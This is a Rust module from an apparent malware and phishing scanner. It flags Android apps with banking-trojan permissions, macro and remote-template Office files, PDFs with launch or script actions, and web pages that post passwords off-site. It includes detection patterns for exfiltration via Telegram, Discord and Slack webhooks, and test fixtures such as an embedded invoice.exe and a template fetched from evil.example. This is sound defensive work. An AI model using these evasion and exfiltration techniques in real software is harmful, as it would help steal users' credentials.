//! What a file can do once it's opened: an app's permissions, a document's macros,
//! a PDF's actions and a web page's form. Everything is read in memory, with caps against bombs.

use std::collections::HashSet;
use std::io::{Cursor, Read};
use std::sync::LazyLock;
use std::time::{Duration, Instant};

use regex::Regex;
use regex::bytes::Regex as BytesRegex;
use url::Url;
use zip::CompressionMethod;
use zip::read::ZipFile;

use super::Signal;
use super::file::{self, FileKind};
use super::nested::{self, Found};
use super::pictures::{self, Pictures};
use super::{link, sites};

const MAX_ENTRY_BYTES: u64 = 4 * 1024 * 1024;
/// For one such entry and what is made of it.
const ENTRY_ROOM: u64 = 5 * MAX_ENTRY_BYTES;
const MAX_HTML_BYTES: usize = 20 * 1024 * 1024;
/// The copies of a page of odd bytes while it is looked through.
const PAGE_COPIES: usize = 10;
/// Unpacked for nothing, from pages that turn out broken.
const MAX_WASTED_BYTES: usize = 5 * MAX_HTML_BYTES;
/// For everything inside one archive, or a PDF's pictures.
pub(super) const ARCHIVE_BUDGET: Duration = Duration::from_secs(5);
const MAX_STREAM_BYTES: u64 = 16 * 1024 * 1024;
const MAX_INFLATED_BYTES: u64 = 64 * 1024 * 1024;
const MAX_STRINGS: usize = 50_000;
/// Permission and package names are short; offsets can all point at one long string.
const MAX_STRING_CHARS: usize = 512;
const MAX_POOL_BYTES: usize = 2 * 1024 * 1024;
const MAX_LINKS: usize = 3;
/// Enough sites to find the unknown ones; a file stuffed with links isn't read further.
const MAX_LINK_HOSTS: usize = 50;
const MAX_PACKAGE_CHARS: usize = 100;
pub(super) const OLE: &[u8] = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1";

/// Something an Android app asks to be allowed to do that bank-stealing apps rely on.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum Power {
    ReadsSms,
    ControlsScreen,
    DrawsOverApps,
    DeviceAdmin,
    InstallsApps,
    ReadsNotifications,
    ReadsCards,
}

const POWERS: &[(Power, &[&str])] = &[
    (
        Power::ReadsSms,
        &[
            "android.permission.READ_SMS",
            "android.permission.RECEIVE_SMS",
        ],
    ),
    (
        Power::ControlsScreen,
        &[
            "android.permission.BIND_ACCESSIBILITY_SERVICE",
            "android.accessibilityservice.AccessibilityService",
        ],
    ),
    (
        Power::DrawsOverApps,
        &["android.permission.SYSTEM_ALERT_WINDOW"],
    ),
    (
        Power::DeviceAdmin,
        &[
            "android.permission.BIND_DEVICE_ADMIN",
            "android.app.action.DEVICE_ADMIN_ENABLED",
        ],
    ),
    (
        Power::InstallsApps,
        &["android.permission.REQUEST_INSTALL_PACKAGES"],
    ),
    (
        Power::ReadsNotifications,
        &["android.permission.BIND_NOTIFICATION_LISTENER_SERVICE"],
    ),
    (
        Power::ReadsCards,
        &[
            "android.permission.NFC",
            "android.permission.BIND_NFC_SERVICE",
        ],
    ),
];

#[derive(Default)]
pub struct Inside {
    pub signals: Vec<Signal>,
    pub package: Option<String>,
    pub powers: Vec<Power>,
    pub links: Vec<Url>,
    pub locked: bool,
    pub qrs: Vec<String>,
    pub pictures: Pictures,
    /// Some of it was too big to read.
    pub cut: bool,
    pub(super) nested: Found,
}

impl Inside {
    /// Adds what another app in the same file can do.
    fn add(&mut self, app: Self) {
        for signal in app.signals {
            if !self.signals.contains(&signal) {
                self.signals.push(signal);
            }
        }
        for power in app.powers {
            if !self.powers.contains(&power) {
                self.powers.push(power);
            }
        }
        self.package = self.package.take().or(app.package);
        self.cut |= app.cut;
    }
}

pub fn look(kind: FileKind, bytes: &[u8]) -> Inside {
    match kind {
        FileKind::AndroidApp => app(bytes),
        FileKind::Archive => archive(bytes),
        FileKind::Document => {
            let _room = pictures::room(ENTRY_ROOM, &mut Instant::now());
            document(bytes)
        }
        FileKind::Pdf => pdf(bytes),
        FileKind::WebPage => {
            let read = bytes.len().min(MAX_HTML_BYTES);
            let _room = pictures::room((PAGE_COPIES * read) as u64, &mut Instant::now());
            web_page(bytes)
        }
        _ => Inside::default(),
    }
}

pub(super) fn document(bytes: &[u8]) -> Inside {
    let signals = [
        (has_macros(bytes), Signal::MacroDocument),
        (loads_on_open(bytes), Signal::LoadsOnOpen),
        (holds_program(bytes), Signal::ProgramInArchive),
    ];
    let found = signals.into_iter().filter(|(found, _)| *found);
    Inside {
        signals: found.map(|(_, signal)| signal).collect(),
        locked: is_locked_office(bytes),
        ..Inside::default()
    }
}

/// An .xapk or .apks is a zip around the app itself.
fn app(bytes: &[u8]) -> Inside {
    let is_bundle = file::open_zip(bytes)
        .is_some_and(|zip| zip.index_for_name("AndroidManifest.xml").is_none());
    let mut app = Inside::default();
    if !is_bundle {
        let _room = pictures::room(ENTRY_ROOM, &mut Instant::now());
        app = single_app(bytes);
    }
    let found = nested::apps(bytes);
    let is_risky = |app: &Inside| !app.powers.is_empty();
    // Some honest apps carry a small helper app.
    if !is_bundle
        && (found.apps.iter().any(is_risky)
            || !found.apps.is_empty() && app.powers.contains(&Power::InstallsApps))
    {
        app.signals.push(Signal::ProgramInArchive);
    }
    app.cut |= found.entries.cut;
    found.apps.into_iter().for_each(|inner| app.add(inner));
    app
}

pub(super) fn single_app(bytes: &[u8]) -> Inside {
    let Some(manifest) = zip_entry(bytes, "AndroidManifest.xml", MAX_ENTRY_BYTES) else {
        return Inside {
            signals: dodges_scanners(bytes)
                .then_some(Signal::TamperedApp)
                .into_iter()
                .collect(),
            ..Inside::default()
        };
    };
    let strings = chunks(&manifest)
        .into_iter()
        .find(|(kind, _)| *kind == STRING_POOL)
        .map(|(_, pool)| strings(pool))
        .unwrap_or_default();
    let powers: Vec<Power> = POWERS
        .iter()
        .filter(|(_, names)| {
            strings
                .iter()
                .any(|string| names.contains(&string.as_str()))
        })
        .map(|(power, _)| *power)
        .collect();
    let package = package_name(&manifest, &strings);
    let mut signals: Vec<Signal> = powers.iter().copied().map(Signal::AppPower).collect();
    // Android doesn't mind the wrong type here, but many scanners give up.
    if package.is_some() && u16_at(&manifest, 0) != Some(XML) {
        signals.push(Signal::TamperedApp);
    }
    if powers.contains(&Power::ReadsSms)
        && (powers.contains(&Power::ControlsScreen) || powers.contains(&Power::DrawsOverApps))
    {
        signals.push(Signal::StealsCodes);
    }
    Inside {
        signals,
        cut: package.is_none(),
        package: package.map(|name| name.chars().take(MAX_PACKAGE_CHARS).collect()),
        powers,
        ..Inside::default()
    }
}

/// Android opens a manifest marked as locked or packed in an unknown way; most scanners don't.
fn dodges_scanners(bytes: &[u8]) -> bool {
    let Some(mut archive) = file::open_zip(bytes) else {
        return false;
    };
    (0..archive.len()).any(|index| {
        archive.by_index_raw(index).is_ok_and(|entry| {
            entry.name().is_ok_and(|name| name == "AndroidManifest.xml")
                && (entry.encrypted()
                    || !matches!(
                        entry.compression(),
                        CompressionMethod::Stored | CompressionMethod::Deflated
                    ))
        })
    })
}

/// Zipped web pages are only flagged by what they do, since site and blog exports are full of them.
fn archive(bytes: &[u8]) -> Inside {
    let mut nested = nested::look(bytes);
    let mut inside = Inside::default();
    for app in std::mem::take(&mut nested.apps) {
        inside.add(app);
    }
    inside.add(Inside {
        signals: std::mem::take(&mut nested.signals),
        ..Inside::default()
    });
    inside.nested = nested;
    let mut started = Instant::now();
    // Opened once, since finding each page by name in a new copy takes minutes in a zip of thousands.
    let Some(mut archive) = file::open_zip(bytes) else {
        return inside;
    };
    let (mut room, mut wasted) = (MAX_HTML_BYTES, 0);
    for index in 0..archive.len() {
        let is_page = archive.name_for_index(index).is_some_and(|name| {
            name.is_ok_and(|name| file::kind_from_name(&name) == Some(FileKind::WebPage))
        });
        if !is_page {
            continue;
        }
        if wasted >= MAX_WASTED_BYTES || started.elapsed() > ARCHIVE_BUDGET {
            inside.cut = true;
            break;
        }
        let size = archive.by_index_raw(index).map_or(0, |page| page.size());
        let read = PAGE_COPIES as u64 * size.min(room as u64);
        let _room = pictures::room(read, &mut started);
        let html = match archive.by_index(index) {
            Ok(page) => unpack(page, room as u64),
            Err(_) => Err(0),
        };
        let html = match html {
            Ok(html) => html,
            Err(tried) => {
                inside.cut = true;
                wasted += tried;
                continue;
            }
        };
        room -= html.len();
        for signal in web_page(&html).signals {
            if !inside.signals.contains(&signal) {
                inside.signals.push(signal);
            }
        }
    }
    inside
}

/// An entry declared bigger than `cap` is skipped rather than read, so a padded manifest goes unread;
/// the app is still flagged as an app.
pub(super) fn zip_entry(bytes: &[u8], name: &str, cap: u64) -> Option<Vec<u8>> {
    let mut archive = file::open_zip(bytes)?;
    unpack(archive.by_name(name).ok()?, cap).ok()
}

/// The error is how much was unpacked before it.
fn unpack(entry: ZipFile<Cursor<&[u8]>>, cap: u64) -> Result<Vec<u8>, usize> {
    if entry.size() > cap {
        return Err(0);
    }
    let mut out = Vec::with_capacity(entry.size() as usize);
    match entry.take(cap).read_to_end(&mut out) {
        Ok(_) => Ok(out),
        Err(_) => Err(out.len()),
    }
}

// Android's compiled XML: a string pool, then element chunks that point into it.
const XML: u16 = 0x0003;
const STRING_POOL: u16 = 0x0001;
const START_ELEMENT: u16 = 0x0102;
const UTF8_POOL: u32 = 1 << 8;

fn u16_at(bytes: &[u8], at: usize) -> Option<u16> {
    Some(u16::from_le_bytes(
        bytes.get(at..at.checked_add(2)?)?.try_into().ok()?,
    ))
}

fn u32_at(bytes: &[u8], at: usize) -> Option<u32> {
    Some(u32::from_le_bytes(
        bytes.get(at..at.checked_add(4)?)?.try_into().ok()?,
    ))
}

fn chunks(xml: &[u8]) -> Vec<(u16, &[u8])> {
    let mut out = Vec::new();
    let mut at = u16_at(xml, 2).map_or(8, usize::from);
    while let (Some(kind), Some(size)) = (u16_at(xml, at), u32_at(xml, at + 4)) {
        let size = size as usize;
        let Some(chunk) = xml.get(at..at.saturating_add(size)).filter(|_| size >= 8) else {
            break;
        };
        out.push((kind, chunk));
        at += size;
    }
    out
}

/// Every string in the pool, by index; unreadable ones are empty so indexes still line up.
fn strings(pool: &[u8]) -> Vec<String> {
    let (Some(header), Some(count), Some(flags), Some(start)) = (
        u16_at(pool, 2),
        u32_at(pool, 8),
        u32_at(pool, 16),
        u32_at(pool, 20),
    ) else {
        return Vec::new();
    };
    let mut budget = MAX_POOL_BYTES;
    (0..(count as usize).min(MAX_STRINGS))
        .map(|index| {
            let at = u32_at(pool, usize::from(header) + index * 4)
                .and_then(|offset| (start as usize).checked_add(offset as usize));
            let string = at
                .and_then(|at| {
                    if flags & UTF8_POOL != 0 {
                        utf8_string(pool, at)
                    } else {
                        utf16_string(pool, at)
                    }
                })
                .filter(|string| string.len() <= budget)
                .unwrap_or_default();
            budget -= string.len();
            string
        })
        .collect()
}

fn utf16_string(pool: &[u8], at: usize) -> Option<String> {
    let first = u16_at(pool, at)?;
    let (len, data) = if first & 0x8000 != 0 {
        let len = (usize::from(first & 0x7fff) << 16) | usize::from(u16_at(pool, at + 2)?);
        (len, at + 4)
    } else {
        (usize::from(first), at + 2)
    };
    let units: Vec<u16> = (0..len.min(MAX_STRING_CHARS))
        .map(|index| u16_at(pool, data + index * 2))
        .collect::<Option<_>>()?;
    Some(String::from_utf16_lossy(&units))
}

fn utf8_string(pool: &[u8], at: usize) -> Option<String> {
    let length = |at: usize| -> Option<(usize, usize)> {
        let first = *pool.get(at)?;
        if first & 0x80 != 0 {
            Some((
                (usize::from(first & 0x7f) << 8) | usize::from(*pool.get(at + 1)?),
                at + 2,
            ))
        } else {
            Some((usize::from(first), at + 1))
        }
    };
    let (_, at) = length(at)?;
    let (len, data) = length(at)?;
    let len = len.min(MAX_STRING_CHARS);
    Some(String::from_utf8_lossy(pool.get(data..data.checked_add(len)?)?).into_owned())
}

fn package_name(xml: &[u8], strings: &[String]) -> Option<String> {
    let string = |index: u32| strings.get(index as usize).filter(|text| !text.is_empty());
    let (ext, element) = chunks(xml)
        .into_iter()
        .filter(|(kind, _)| *kind == START_ELEMENT)
        .find_map(|(_, element)| {
            let ext = usize::from(u16_at(element, 2)?);
            (string(u32_at(element, ext + 4)?)? == "manifest").then_some((ext, element))
        })?;
    let start = ext + usize::from(u16_at(element, ext + 8)?);
    let size = usize::from(u16_at(element, ext + 10)?);
    let count = usize::from(u16_at(element, ext + 12)?);
    (0..count).find_map(|index| {
        let attribute = start + index * size;
        if string(u32_at(element, attribute + 4)?)? != "package" {
            return None;
        }
        let raw = string(u32_at(element, attribute + 8)?);
        raw.or_else(|| string(u32_at(element, attribute + 16)?))
            .cloned()
    })
}

fn has_macros(bytes: &[u8]) -> bool {
    if bytes.starts_with(OLE) {
        let name: Vec<u8> = "_VBA_PROJECT"
            .encode_utf16()
            .flat_map(u16::to_le_bytes)
            .collect();
        return bytes.windows(name.len()).any(|window| window == name);
    }
    file::open_zip(bytes).is_some_and(|archive| {
        archive
            .file_names()
            .filter_map(Result::ok)
            .map(|name| name.to_ascii_lowercase())
            .any(|name| name.ends_with("vbaproject.bin") || name.contains("/macrosheets/"))
    })
}

const MAX_OBJECTS: usize = 20;
const MAX_OBJECT_BYTES: u64 = 256 * 1024;
/// A file dropped into a document keeps its name, then its old path.
static PACKED_OBJECT: LazyLock<BytesRegex> = LazyLock::new(|| {
    BytesRegex::new(r"(?s-u)\x02\x00([^\x00]{1,255})\x00[^\x00]{1,255}\x00").expect("valid regex")
});

fn holds_program(bytes: &[u8]) -> bool {
    let names_program = |object: &[u8]| {
        PACKED_OBJECT.captures_iter(object).any(|captures| {
            file::kind_from_name(&String::from_utf8_lossy(&captures[1]))
                .is_some_and(file::is_program)
        })
    };
    if bytes.starts_with(OLE) {
        return names_program(bytes);
    }
    let Some(mut archive) = file::open_zip(bytes) else {
        return false;
    };
    let objects: Vec<String> = archive
        .file_names()
        .filter_map(Result::ok)
        .filter(|name| name.contains("/embeddings/"))
        .take(MAX_OBJECTS)
        .map(|name| name.into_owned())
        .collect();
    objects.iter().any(|name| {
        let mut head = Vec::new();
        archive.by_name(name).is_ok_and(|object| {
            let _ = object.take(MAX_OBJECT_BYTES).read_to_end(&mut head);
            names_program(&head)
        })
    })
}

/// Office wraps a document that needs a password in an old-style file with this stream.
fn is_locked_office(bytes: &[u8]) -> bool {
    let name: Vec<u8> = "EncryptedPackage"
        .encode_utf16()
        .flat_map(u16::to_le_bytes)
        .collect();
    bytes.starts_with(OLE) && bytes.windows(name.len()).any(|window| window == name)
}

const MAX_RELATION_FILES: usize = 20;
static REMOTE_PART: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?is)<Relationship\s[^>]*/(?:attachedTemplate|oleObject|frame)["'][^>]*>"#)
        .expect("valid regex")
});
static REMOTE_TARGET: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)Target\s*=\s*["'](?:mhtml:)?https?://"#).expect("valid regex")
});

/// A template or object fetched from the web, or an RTF object that runs without a click.
fn loads_on_open(bytes: &[u8]) -> bool {
    if bytes.starts_with(file::RTF) {
        let object = br"\objupdate";
        return bytes.windows(object.len()).any(|window| window == object);
    }
    let relations: Vec<String> = file::open_zip(bytes)
        .map(|archive| {
            archive
                .file_names()
                .filter_map(Result::ok)
                .filter(|name| name.ends_with(".rels"))
                .take(MAX_RELATION_FILES)
                .map(|name| name.into_owned())
                .collect()
        })
        .unwrap_or_default();
    relations.iter().any(|name| {
        zip_entry(bytes, name, MAX_ENTRY_BYTES).is_some_and(|xml| {
            REMOTE_PART
                .find_iter(&String::from_utf8_lossy(&xml))
                .any(|part| REMOTE_TARGET.is_match(part.as_str()))
        })
    })
}

static PDF_SCRIPT: LazyLock<BytesRegex> =
    LazyLock::new(|| BytesRegex::new(r"(?-u)/JavaScript|/JS[\s/(<\[]").expect("valid regex"));
static PDF_URI: LazyLock<BytesRegex> = LazyLock::new(|| {
    BytesRegex::new(r"(?-u)/URI\s*\(((?:[^)\\]|\\.){1,2048})\)").expect("valid regex")
});
static PDF_FILE_NAME: LazyLock<BytesRegex> =
    LazyLock::new(|| BytesRegex::new(r"(?-u)/U?F\s*\(([^()]{1,255})\)").expect("valid regex"));

static PDF_LOCK: LazyLock<BytesRegex> = LazyLock::new(|| {
    BytesRegex::new(r"(?-u)/Encrypt\s*(?:\d+\s+\d+\s+R|<<)").expect("valid regex")
});
/// Long enough not to turn up by chance in a picture or font.
static PDF_ACTION: LazyLock<BytesRegex> = LazyLock::new(|| {
    BytesRegex::new(r"(?-u)/Launch|/JavaScript|/EmbeddedFile").expect("valid regex")
});

/// A PDF's own words, without its pictures and fonts: short names like "/JS" turn up by chance in
/// those. Objects can hide in compressed streams, and names can be spelled with #hex escapes.
fn pdf_text(bytes: &[u8]) -> (Vec<u8>, bool) {
    let (mut text, mut from, mut cut) = (Vec::new(), 0, false);
    let mut room = MAX_INFLATED_BYTES;
    for stream in pictures::streams(bytes) {
        text.extend(unescape_names(&bytes[from..stream.start]));
        from = stream.end;
        let cap = MAX_STREAM_BYTES.min(room);
        let mut data = match pictures::is_picture(&stream) {
            true => Vec::new(),
            false => pictures::inflate(stream.data, cap),
        };
        cut |= data.len() as u64 == cap;
        room -= data.len() as u64;
        if data.is_empty() {
            data = stream.data.to_vec();
        }
        let data = unescape_names(&data);
        let head = &data[..data.len().min(4096)];
        let binary = head.iter().filter(|byte| !byte.is_ascii()).count() * 3 > head.len();
        if !binary || PDF_ACTION.is_match(&data) {
            text.extend(data);
        }
    }
    text.extend(unescape_names(&bytes[from..]));
    (text, cut)
}

fn pdf(bytes: &[u8]) -> Inside {
    let locked = PDF_LOCK.is_match(bytes);
    let (qrs, pictures) = match locked {
        true => Default::default(),
        false => pictures::qr_codes(bytes),
    };
    let unpacked = bytes.len() as u64 + pictures::unpacked(bytes, MAX_INFLATED_BYTES);
    // Twice, for a stream and its copy, and the text while it grows.
    let _room = pictures::room(2 * unpacked, &mut Instant::now());
    let (text, cut) = pdf_text(bytes);

    let contains = |needle: &[u8]| text.windows(needle.len()).any(|window| window == needle);
    let mut signals = Vec::new();
    if contains(b"/Launch") {
        signals.push(Signal::PdfLaunch);
    }
    if PDF_SCRIPT.is_match(&text) {
        signals.push(Signal::PdfScript);
    }
    let program_inside = contains(b"/EmbeddedFile")
        && PDF_FILE_NAME.captures_iter(&text).any(|captures| {
            file::kind_from_name(&String::from_utf8_lossy(&captures[1]))
                .is_some_and(|kind| kind.is_dangerous() && kind != FileKind::WebPage)
        });
    if program_inside {
        signals.push(Signal::ProgramInArchive);
    }
    let links = PDF_URI.captures_iter(&text).filter_map(|captures| {
        link::parse_http_url(&String::from_utf8_lossy(&captures[1]).replace('\\', ""))
    });
    Inside {
        signals,
        links: pick_links(links),
        locked,
        qrs,
        pictures,
        cut,
        ..Inside::default()
    }
}

fn unescape_names(bytes: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(bytes.len());
    let mut index = 0;
    while index < bytes.len() {
        let hex = bytes
            .get(index + 1..index + 3)
            .and_then(|hex| std::str::from_utf8(hex).ok())
            .and_then(|hex| u8::from_str_radix(hex, 16).ok());
        match (bytes[index], hex) {
            (b'#', Some(byte)) => {
                out.push(byte);
                index += 3;
            }
            (byte, _) => {
                out.push(byte);
                index += 1;
            }
        }
    }
    out
}

static EXFILTRATION: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)api\.telegram\.org/bot|discord(?:app)?\.com/api/webhooks|hooks\.slack\.com/")
        .expect("valid regex")
});
/// A program or archive written into the page as base64.
static HIDDEN_FILE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"["'`,](?:TVqQ|TVpQ|TVoA|UEsDB|N3q8rycc|UmFyIRo)[A-Za-z0-9+/]{16}"#)
        .expect("valid regex")
});
static SAVES_FILE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)createObjectURL|msSaveOrOpenBlob|msSaveBlob|data:application/")
        .expect("valid regex")
});
static FORM_ACTION: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?is)<form[^>]+action\s*=\s*["']?(https?://[^"'\s>]+)"#).expect("valid regex")
});
static PAGE_LINK: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"(?is)<form[^>]+action\s*=\s*["']?(https?://[^"'\s>]+)|http-equiv\s*=\s*["']?refresh[^>]*?url\s*=\s*["']?(https?://[^"'\s>]+)|(?:location(?:\.href)?\s*=|location\.replace\(|window\.open\()\s*["'](https?://[^"']+)|<iframe[^>]+src\s*=\s*["']?(https?://[^"'\s>]+)"#,
    )
    .expect("valid regex")
});

pub(super) fn web_page(bytes: &[u8]) -> Inside {
    let html = String::from_utf8_lossy(&bytes[..bytes.len().min(MAX_HTML_BYTES)]);
    let mut signals = link::html_signals(&html);
    // A saved login page that posts to a website is how phishing kits send what's typed;
    // a page saved from the bank's own site posts back to the bank.
    let posts_password = signals.contains(&Signal::PasswordPage)
        && FORM_ACTION.captures_iter(&html).any(|captures| {
            link::parse_http_url(&captures[1])
                .and_then(|url| url.host_str().map(sites::identify))
                .is_none_or(|site| site.is_none_or(|site| site.kind.has_public_pages()))
        });
    if EXFILTRATION.is_match(&html) || posts_password {
        signals.push(Signal::SendsToAttacker);
    }
    if HIDDEN_FILE.is_match(&html) && SAVES_FILE.is_match(&html) {
        signals.push(Signal::DropsFile);
    }
    let links = PAGE_LINK.captures_iter(&html).filter_map(|captures| {
        captures
            .iter()
            .skip(1)
            .flatten()
            .next()
            .and_then(|url| link::parse_http_url(url.as_str()))
    });
    Inside {
        signals,
        links: pick_links(links),
        cut: bytes.len() > MAX_HTML_BYTES,
        ..Inside::default()
    }
}

/// One link per site, unknown sites first, since well-known ones say little.
fn pick_links(links: impl Iterator<Item = Url>) -> Vec<Url> {
    let mut hosts = HashSet::new();
    let (mut unknown, mut known) = (Vec::new(), Vec::new());
    for url in links {
        let Some(host) = url.host_str() else {
            continue;
        };
        if !hosts.insert(host.to_owned()) {
            continue;
        }
        if sites::identify(host).is_some() {
            known.push(url);
        } else {
            unknown.push(url);
        }
        if unknown.len() >= MAX_LINKS || hosts.len() >= MAX_LINK_HOSTS {
            break;
        }
    }
    unknown.extend(known);
    unknown.truncate(MAX_LINKS);
    unknown
}

#[cfg(test)]
pub(crate) mod tests {
    use std::io::Write;

    use super::*;

    /// A compiled manifest holding `strings`, with `<manifest package=...>` as its first element.
    pub(crate) fn manifest(package: &str, permissions: &[&str]) -> Vec<u8> {
        let mut strings = vec!["manifest", "package", package];
        strings.extend_from_slice(permissions);
        let mut data = Vec::new();
        let mut offsets = Vec::new();
        for string in &strings {
            offsets.push(data.len() as u32);
            let units: Vec<u16> = string.encode_utf16().collect();
            data.extend_from_slice(&(units.len() as u16).to_le_bytes());
            units
                .iter()
                .for_each(|unit| data.extend_from_slice(&unit.to_le_bytes()));
            data.extend_from_slice(&[0, 0]);
        }
        let header = 28;
        let start = header + 4 * strings.len();
        let mut pool = Vec::new();
        pool.extend_from_slice(&STRING_POOL.to_le_bytes());
        pool.extend_from_slice(&(header as u16).to_le_bytes());
        pool.extend_from_slice(&((start + data.len()) as u32).to_le_bytes());
        pool.extend_from_slice(&(strings.len() as u32).to_le_bytes());
        pool.extend_from_slice(&[0; 4]);
        pool.extend_from_slice(&0u32.to_le_bytes());
        pool.extend_from_slice(&(start as u32).to_le_bytes());
        pool.extend_from_slice(&[0; 4]);
        offsets
            .iter()
            .for_each(|offset| pool.extend_from_slice(&offset.to_le_bytes()));
        pool.extend(data);

        let mut element = Vec::new();
        element.extend_from_slice(&START_ELEMENT.to_le_bytes());
        element.extend_from_slice(&16u16.to_le_bytes());
        element.extend_from_slice(&(16u32 + 20 + 20).to_le_bytes());
        element.extend_from_slice(&[0; 8]);
        element.extend_from_slice(&u32::MAX.to_le_bytes());
        element.extend_from_slice(&0u32.to_le_bytes());
        element.extend_from_slice(&20u16.to_le_bytes());
        element.extend_from_slice(&20u16.to_le_bytes());
        element.extend_from_slice(&1u16.to_le_bytes());
        element.extend_from_slice(&[0; 6]);
        element.extend_from_slice(&u32::MAX.to_le_bytes());
        element.extend_from_slice(&1u32.to_le_bytes());
        element.extend_from_slice(&2u32.to_le_bytes());
        element.extend_from_slice(&8u16.to_le_bytes());
        element.extend_from_slice(&[0, 3]);
        element.extend_from_slice(&2u32.to_le_bytes());

        let mut xml = Vec::new();
        xml.extend_from_slice(&XML.to_le_bytes());
        xml.extend_from_slice(&8u16.to_le_bytes());
        xml.extend_from_slice(&((8 + pool.len() + element.len()) as u32).to_le_bytes());
        xml.extend(pool);
        xml.extend(element);
        xml
    }

    pub(crate) fn zipped(entries: &[(&str, &[u8])]) -> Vec<u8> {
        let mut writer = zip::ZipWriter::new(Cursor::new(Vec::new()));
        for (name, bytes) in entries {
            let options = zip::write::SimpleFileOptions::default()
                .compression_method(zip::CompressionMethod::Deflated);
            writer.start_file(*name, options).unwrap();
            writer.write_all(bytes).unwrap();
        }
        writer.finish().unwrap().into_inner()
    }

    #[test]
    fn a_zip_of_thousands_of_pages_is_read_quickly() {
        let names: Vec<String> = (0..5_000).map(|page| format!("{page}.html")).collect();
        let mut pages: Vec<(&str, &[u8])> =
            names.iter().map(|name| (name.as_str(), &b""[..])).collect();
        pages.push(("login.html", b"<input type=password>"));
        let zip = zipped(&pages);
        let started = std::time::Instant::now();
        let inside = archive(&zip);
        assert!(started.elapsed() < std::time::Duration::from_secs(5));
        assert_eq!(inside.signals, [Signal::PasswordPage]);
        assert!(!inside.cut);
    }

    /// A zip whose directory lists its only file under many names, each with a wrong checksum,
    /// followed by the `last` entry.
    fn broken_pages(count: usize, page: &[u8], last: (&str, &[u8])) -> Vec<u8> {
        let mut zip = zipped(&[("00000.html", page), last]);
        let end = zip.len() - 22;
        let directory = u32::from_le_bytes(zip[end + 16..end + 20].try_into().unwrap()) as usize;
        let tail = zip.split_off(end);
        let records = zip.split_off(directory);
        let (page, last) = records.split_at(46 + "00000.html".len());
        for number in 0..count {
            let mut record = page.to_vec();
            record[16..20].fill(7);
            record[46..51].copy_from_slice(format!("{number:05}").as_bytes());
            zip.extend(record);
        }
        zip.extend(last);
        let size = (zip.len() - directory) as u32;
        let entries = (count as u16 + 1).to_le_bytes();
        zip.extend(&tail[..8]);
        zip.extend([entries, entries].concat());
        zip.extend(size.to_le_bytes());
        zip.extend(&tail[16..]);
        zip
    }

    #[test]
    fn broken_pages_are_not_unpacked_without_end() {
        let login = ("login.html", &b"<input type=password>"[..]);
        let page = vec![b'a'; MAX_HTML_BYTES - 1];
        let few = archive(&broken_pages(3, &page, login));
        assert_eq!(few.signals, [Signal::PasswordPage]);
        assert!(few.cut);
        let started = std::time::Instant::now();
        assert!(archive(&broken_pages(20_000, &page, login)).cut);
        assert!(started.elapsed() < std::time::Duration::from_secs(60));
    }

    #[test]
    fn a_manifest_repeated_thousands_of_times_is_read_quickly() {
        let mut xml = manifest("org.example.app", &[]);
        let start = xml.len() - 56;
        assert_eq!(u16_at(&xml, start), Some(START_ELEMENT));
        let mut element = xml.split_off(start);
        // Many attributes of no size, none of them the package.
        element[26..28].fill(0);
        element[28..30].fill(0xff);
        element[40..44].fill(0);
        xml.extend(element.repeat(60_000));
        let app = zipped(&[("AndroidManifest.xml", &xml)]);
        let started = std::time::Instant::now();
        assert_eq!(look(FileKind::AndroidApp, &app).package, None);
        assert!(started.elapsed() < std::time::Duration::from_secs(20));
    }

    #[test]
    fn app_bundles_show_what_the_app_inside_can_do() {
        let app = zipped(&[(
            "AndroidManifest.xml",
            &manifest("org.example.app", &["android.permission.READ_SMS"]),
        )]);
        let bundle = zipped(&[("config.arm64.apk", b"PK"), ("base.apk", &app)]);
        assert_eq!(
            look(FileKind::AndroidApp, &bundle).powers,
            [Power::ReadsSms]
        );
        let deep = zipped(&[("base.apk", &zipped(&[("base.apk", &app)]))]);
        assert!(look(FileKind::AndroidApp, &deep).powers.is_empty());
    }

    #[test]
    fn programs_and_old_macros_inside_documents_are_flagged() {
        let types = ("[Content_Types].xml", b"<Types/>".as_slice());
        let mut object = OLE.to_vec();
        object.extend(b"\x02\0invoice.exe\0C:\\a\\invoice.exe\0MZ");
        let with = |name: &str, bytes: &[u8]| {
            look(FileKind::Document, &zipped(&[types, (name, bytes)])).signals
        };
        assert_eq!(
            with("word/embeddings/oleObject1.bin", &object),
            [Signal::ProgramInArchive]
        );
        assert!(with("word/embeddings/oleObject1.bin", b"\0chart.xlsx\0").is_empty());
        assert_eq!(
            with("xl/macrosheets/sheet1.xml", b"<m/>"),
            [Signal::MacroDocument]
        );
        let rels = b"<Relationship Type='http://x/attachedTemplate' Target='https://evil.example/a.dotm'/>";
        assert_eq!(
            with("word/_rels/settings.xml.rels", rels),
            [Signal::LoadsOnOpen]
        );
    }

    #[test]
    fn apps_show_what_they_can_do() {
        let trojan = zipped(&[(
            "AndroidManifest.xml",
            &manifest(
                "com.aba.update",
                &[
                    "android.permission.RECEIVE_SMS",
                    "android.permission.BIND_ACCESSIBILITY_SERVICE",
                    "android.permission.INTERNET",
                ],
            ),
        )]);
        let inside = look(FileKind::AndroidApp, &trojan);
        assert_eq!(inside.package.as_deref(), Some("com.aba.update"));
        assert_eq!(inside.powers, [Power::ReadsSms, Power::ControlsScreen]);
        assert!(inside.signals.contains(&Signal::StealsCodes));

        let game = zipped(&[(
            "AndroidManifest.xml",
            &manifest("org.example.game", &["android.permission.INTERNET"]),
        )]);
        let inside = look(FileKind::AndroidApp, &game);
        assert!(inside.signals.is_empty() && inside.powers.is_empty());

        let wrapped = zipped(&[("update.apk", &trojan)]);
        assert!(
            look(FileKind::Archive, &wrapped)
                .signals
                .contains(&Signal::StealsCodes)
        );
        assert!(
            look(FileKind::AndroidApp, b"PK\x03\x04 broken")
                .signals
                .is_empty()
        );
    }

    #[test]
    fn apps_that_read_notifications_or_cards_are_noted() {
        let powers = |permission: &str| {
            let app = zipped(&[(
                "AndroidManifest.xml",
                &manifest("org.example.app", &[permission]),
            )]);
